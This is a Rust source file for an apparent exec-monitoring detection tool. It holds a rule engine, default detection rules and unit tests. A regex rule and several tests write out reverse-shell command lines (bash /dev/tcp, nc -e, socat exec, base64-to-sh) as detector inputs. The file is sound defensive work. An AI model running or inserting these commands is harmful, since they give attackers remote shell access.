//! Rule model and matcher.

use std::collections::{BTreeSet, HashSet};
use std::os::unix::fs::MetadataExt;
use std::path::PathBuf;

use anyhow::{bail, Context, Result};
use globset::{Glob, GlobSet, GlobSetBuilder};
use regex::Regex;
use serde::Deserialize;

use crate::config::{RuleConfig, WhenConfig, COMM_MAX};
use crate::event::ExecEvent;

pub use sysdrome_proto::Severity;

pub fn basename(path: &str) -> &str {
    path.rsplit('/').next().unwrap_or(path)
}

/// The kernel's `dev_t` encoding (`MKDEV`), as found in `super_block.s_dev`.
fn kernel_dev(st_dev: u64) -> u32 {
    (libc::major(st_dev) << 20) | libc::minor(st_dev)
}

/// What counts as a shell: by name, and by the identity of the file so that
/// symlinks and hard links under other names are recognised too.
#[derive(Debug, Default)]
pub struct ShellSet {
    names: BTreeSet<String>,
    paths: Vec<PathBuf>,
    inodes: HashSet<(u32, u64)>,
}

impl ShellSet {
    /// Paths that do not exist on this host contribute their name only.
    /// File identities come from `stat` here, which is all there is without
    /// the kernel side (`--replay`); see `set_identities`.
    pub fn new(paths: &[PathBuf]) -> Result<Self> {
        let mut set = Self { paths: paths.to_vec(), ..Self::default() };
        for p in paths {
            let Some(name) = p.file_name() else {
                bail!("shells.paths entry {p:?} has no file name");
            };
            set.names.insert(name.to_string_lossy().into_owned());
            if let Ok(md) = std::fs::metadata(p) {
                set.inodes.insert((kernel_dev(md.dev()), md.ino()));
            }
        }
        Ok(set)
    }

    pub fn paths(&self) -> &[PathBuf] {
        &self.paths
    }

    /// Replace the file identities with the kernel's own, in the form exec
    /// events carry them. `stat` disagrees with those on some filesystems.
    pub fn set_identities(&mut self, identities: impl IntoIterator<Item = (u32, u64)>) {
        self.inodes = identities.into_iter().collect();
    }

    pub fn is_shell(&self, ev: &ExecEvent) -> bool {
        self.names.contains(basename(&ev.filename))
            || self.names.contains(basename(&ev.interp))
            || self.inodes.contains(&(ev.exe_dev, ev.exe_ino))
    }
}

#[derive(Debug)]
struct Condition {
    shell: Option<bool>,
    exe_name: Option<HashSet<String>>,
    exe_path: Option<GlobSet>,
    argv_regex: Option<Regex>,
    stdio_socket: Option<bool>,
    fileless: Option<bool>,
    lineage_name: Option<HashSet<String>>,
    uid: Option<HashSet<u32>>,
}

impl Condition {
    fn compile(when: &WhenConfig) -> Result<Self> {
        let w = when;
        let nothing_set = w.shell.is_none()
            && w.exe_name.is_none()
            && w.exe_path.is_none()
            && w.argv_regex.is_none()
            && w.stdio_socket.is_none()
            && w.fileless.is_none()
            && w.lineage_name.is_none()
            && w.uid.is_none();
        if nothing_set {
            bail!("`when` is empty, which would match every exec; use mode = \"paranoid\" for that");
        }

        let exe_path = match &w.exe_path {
            None => None,
            Some(globs) => {
                let mut b = GlobSetBuilder::new();
                for g in globs {
                    b.add(Glob::new(g).with_context(|| format!("bad exe_path glob {g:?}"))?);
                }
                Some(b.build().context("bad exe_path globs")?)
            }
        };
        let argv_regex = match &w.argv_regex {
            None => None,
            Some(r) => Some(Regex::new(r).with_context(|| format!("bad argv_regex {r:?}"))?),
        };
        if let Some(names) = &w.lineage_name {
            check_comm_names("lineage_name", names)?;
        }
        let set = |v: &Option<Vec<String>>| v.as_ref().map(|v| v.iter().cloned().collect());

        Ok(Self {
            shell: w.shell,
            exe_name: set(&w.exe_name),
            exe_path,
            argv_regex,
            stdio_socket: w.stdio_socket,
            fileless: w.fileless,
            lineage_name: set(&w.lineage_name),
            uid: w.uid.as_ref().map(|v| v.iter().copied().collect()),
        })
    }

    fn matches(&self, ev: &ExecEvent, shells: &ShellSet) -> bool {
        let flag = |want: Option<bool>, actual: &dyn Fn() -> bool| want.is_none_or(|w| w == actual());

        flag(self.shell, &|| shells.is_shell(ev))
            && flag(self.stdio_socket, &|| ev.stdio_socket())
            && flag(self.fileless, &|| ev.fileless)
            && self.exe_name.as_ref().is_none_or(|names| {
                names.contains(basename(&ev.filename)) || names.contains(basename(&ev.interp))
            })
            && self.exe_path.as_ref().is_none_or(|globs| globs.is_match(&ev.filename))
            && self.argv_regex.as_ref().is_none_or(|re| re.is_match(&ev.argv.join(" ")))
            && self.lineage_name.as_ref().is_none_or(|names| {
                names.contains(&ev.caller_comm) || ev.ancestors.iter().any(|a| names.contains(&a.comm))
            })
            && self.uid.as_ref().is_none_or(|uids| uids.contains(&ev.uid))
    }
}

/// A name longer than the kernel's comm can never match; say so instead of
/// silently never matching.
pub fn check_comm_names(what: &str, names: &[String]) -> Result<()> {
    for n in names {
        if n.is_empty() {
            bail!("{what}: empty process name");
        }
        if n.len() > COMM_MAX {
            bail!(
                "{what}: {n:?} is longer than {COMM_MAX} bytes; the kernel truncates process \
                 names, use {:?}",
                String::from_utf8_lossy(&n.as_bytes()[..COMM_MAX])
            );
        }
    }
    Ok(())
}

#[derive(Debug)]
pub struct Rule {
    pub id: String,
    pub severity: Severity,
    pub ignore_whitelist: bool,
    when: Condition,
}

#[derive(Debug)]
pub struct RuleEngine {
    shells: ShellSet,
    rules: Vec<Rule>,
}

impl RuleEngine {
    pub fn new(shells: ShellSet, configs: &[RuleConfig]) -> Result<Self> {
        let mut seen = HashSet::new();
        let mut rules = Vec::with_capacity(configs.len());
        for c in configs {
            if c.id.is_empty() {
                bail!("rule with an empty id");
            }
            if !seen.insert(c.id.as_str()) {
                bail!("duplicate rule id {:?}", c.id);
            }
            rules.push(Rule {
                id: c.id.clone(),
                severity: c.severity,
                ignore_whitelist: c.ignore_whitelist,
                when: Condition::compile(&c.when).with_context(|| format!("rule {:?}", c.id))?,
            });
        }
        Ok(Self { shells, rules })
    }

    pub fn shells_mut(&mut self) -> &mut ShellSet {
        &mut self.shells
    }

    pub fn len(&self) -> usize {
        self.rules.len()
    }

    /// Every rule that matches, in configuration order.
    pub fn matching(&self, ev: &ExecEvent) -> Vec<&Rule> {
        self.rules.iter().filter(|r| r.when.matches(ev, &self.shells)).collect()
    }
}

/// The rule set used when the configuration has no `[[rule]]` tables.
pub fn default_rules() -> Vec<RuleConfig> {
    const DEFAULTS: &str = r#"
[[rule]]
id = "shell-exec"
severity = "warning"
when = { shell = true }

[[rule]]
id = "stdio-socket"
severity = "critical"
ignore_whitelist = true
when = { stdio_socket = true }

[[rule]]
id = "service-spawns-shell"
severity = "critical"
when = { shell = true, lineage_name = [
    "nginx", "apache2", "httpd", "lighttpd", "caddy", "php-fpm", "java", "node",
    "uwsgi", "gunicorn", "postgres", "mysqld", "mariadbd", "redis-server", "named",
] }

[[rule]]
id = "exec-from-writable"
severity = "warning"
when = { exe_path = ["/tmp/**", "/var/tmp/**", "/dev/shm/**", "/run/user/**"] }

[[rule]]
id = "exec-fileless"
severity = "critical"
ignore_whitelist = true
when = { fileless = true }

[[rule]]
id = "revshell-argv"
severity = "critical"
when = { argv_regex = '(/dev/(tcp|udp)/|\bn(c|cat)\b.*\s-(e|c)\s|\bsocat\b.*\bexec:|pty\.spawn|\b(ba|da|z)?sh\s+-i\b|base64\s+(-d|--decode)\b.*\|\s*(ba|da|z)?sh\b)' }
"#;
    #[derive(Deserialize)]
    struct File {
        rule: Vec<RuleConfig>,
    }
    toml::from_str::<File>(DEFAULTS).expect("built-in rules are valid").rule
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::event::Ancestor;

    fn ev(filename: &str, argv: &[&str]) -> ExecEvent {
        ExecEvent {
            pid: 100,
            uid: 1000,
            filename: filename.into(),
            interp: filename.into(),
            caller_comm: "bash".into(),
            argv: argv.iter().map(|s| s.to_string()).collect(),
            ..ExecEvent::default()
        }
    }

    fn engine() -> RuleEngine {
        let shells = ShellSet::new(&["/bin/sh".into(), "/bin/bash".into()]).unwrap();
        RuleEngine::new(shells, &default_rules()).unwrap()
    }

    fn ids(engine: &RuleEngine, ev: &ExecEvent) -> Vec<String> {
        engine.matching(ev).iter().map(|r| r.id.clone()).collect()
    }

    #[test]
    fn benign_exec_matches_nothing() {
        assert!(ids(&engine(), &ev("/usr/bin/ls", &["ls", "-l"])).is_empty());
    }

    #[test]
    fn shell_by_name_and_by_interpreter() {
        let e = engine();
        assert_eq!(ids(&e, &ev("/bin/sh", &["sh", "-c", "true"])), ["shell-exec"]);
        let mut script = ev("/opt/app/start", &["/bin/bash", "/opt/app/start"]);
        script.interp = "/bin/bash".into();
        assert_eq!(ids(&e, &script), ["shell-exec"]);
    }

    #[test]
    fn shell_by_inode() {
        let md = std::fs::metadata("/bin/sh").unwrap();
        let shells = ShellSet::new(&["/bin/sh".into()]).unwrap();
        let mut e = ev("/tmp/innocent", &["innocent"]);
        e.exe_dev = kernel_dev(md.dev());
        e.exe_ino = md.ino();
        assert!(shells.is_shell(&e));
        e.exe_ino += 1;
        assert!(!shells.is_shell(&e));

        // The kernel's identities replace the ones from stat.
        let mut shells = shells;
        shells.set_identities([(7, 42)]);
        assert!(!shells.is_shell(&e));
        (e.exe_dev, e.exe_ino) = (7, 42);
        assert!(shells.is_shell(&e));
        assert_eq!(shells.paths(), [PathBuf::from("/bin/sh")]);
    }

    #[test]
    fn service_spawning_a_shell() {
        let mut e = ev("/bin/sh", &["sh", "-c", "id"]);
        e.caller_comm = "php-fpm".into();
        assert_eq!(ids(&engine(), &e), ["shell-exec", "service-spawns-shell"]);

        let mut deep = ev("/bin/sh", &["sh"]);
        deep.ancestors = vec![
            Ancestor { pid: 50, comm: "env".into() },
            Ancestor { pid: 40, comm: "nginx".into() },
        ];
        assert_eq!(ids(&engine(), &deep), ["shell-exec", "service-spawns-shell"]);
    }

    #[test]
    fn writable_dirs_and_fileless() {
        let e = engine();
        assert_eq!(ids(&e, &ev("/tmp/x/payload", &["payload"])), ["exec-from-writable"]);
        assert_eq!(ids(&e, &ev("/dev/shm/a", &["a"])), ["exec-from-writable"]);
        assert!(ids(&e, &ev("/usr/tmp-tools/a", &["a"])).is_empty());

        let mut memfd = ev("/dev/fd/3", &["x"]);
        memfd.fileless = true;
        assert_eq!(ids(&e, &memfd), ["exec-fileless"]);
    }

    #[test]
    fn stdio_socket() {
        let mut e = ev("/usr/bin/cat", &["cat"]);
        e.stdio = vec![crate::attribution::tests::sock(1, "10.0.0.5:80", "10.0.0.9:5000")];
        assert_eq!(ids(&engine(), &e), ["stdio-socket"]);
    }

    #[test]
    fn reverse_shell_command_lines() {
        let e = engine();
        let hit = |argv: &[&str]| ids(&e, &ev("/usr/bin/x", argv)).contains(&"revshell-argv".to_string());
        assert!(hit(&["bash", "-c", "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"]));
        assert!(hit(&["nc", "10.0.0.1", "4444", "-e", "/bin/sh"]));
        assert!(hit(&["socat", "tcp:10.0.0.1:4444", "exec:/bin/sh"]));
        assert!(hit(&["python3", "-c", "import pty; pty.spawn('/bin/sh')"]));
        assert!(hit(&["sh", "-c", "echo aWQK | base64 -d | sh"]));
        assert!(!hit(&["nc", "-z", "host", "80"]));
        assert!(!hit(&["sh", "-c", "make -j8"]));
        assert!(!hit(&["base64", "-d", "file"]));
    }

    #[test]
    fn all_conditions_must_hold_and_false_negates() {
        let cfg: Vec<RuleConfig> = {
            #[derive(Deserialize)]
            struct F {
                rule: Vec<RuleConfig>,
            }
            toml::from_str::<F>(
                r#"
                [[rule]]
                id = "root-non-shell-in-opt"
                severity = "notice"
                when = { shell = false, exe_path = ["/opt/**"], uid = [0] }
                "#,
            )
            .unwrap()
            .rule
        };
        let e = RuleEngine::new(ShellSet::new(&["/bin/sh".into()]).unwrap(), &cfg).unwrap();
        let mut hit = ev("/opt/a/b", &["b"]);
        hit.uid = 0;
        assert_eq!(e.matching(&hit).len(), 1);
        assert!(e.matching(&ev("/opt/a/b", &["b"])).is_empty(), "wrong uid");
        let mut sh = ev("/opt/a/sh", &["sh"]);
        sh.uid = 0;
        assert!(e.matching(&sh).is_empty(), "is a shell");
    }

    #[test]
    fn rejects_bad_rules() {
        let shells = || ShellSet::new(&[]).unwrap();
        let rule = |when: &str| -> RuleConfig {
            toml::from_str(&format!("id = \"r\"\nseverity = \"info\"\nwhen = {when}")).unwrap()
        };
        let err = |rules: &[RuleConfig]| RuleEngine::new(shells(), rules).unwrap_err().to_string();

        assert!(format!("{:#}", RuleEngine::new(shells(), &[rule("{}")]).unwrap_err()).contains("empty"));
        assert!(RuleEngine::new(shells(), &[rule("{ argv_regex = '(' }")]).is_err());
        assert!(RuleEngine::new(shells(), &[rule("{ exe_path = ['[a'] }")]).is_err());
        assert!(RuleEngine::new(shells(), &[rule("{ lineage_name = ['a-very-long-process-name'] }")]).is_err());
        let r = rule("{ shell = true }");
        assert!(err(&[r.clone(), r]).contains("duplicate"));
        assert!(toml::from_str::<RuleConfig>("id='r'\nseverity='info'\nwhen={ shel = true }").is_err());
    }
}
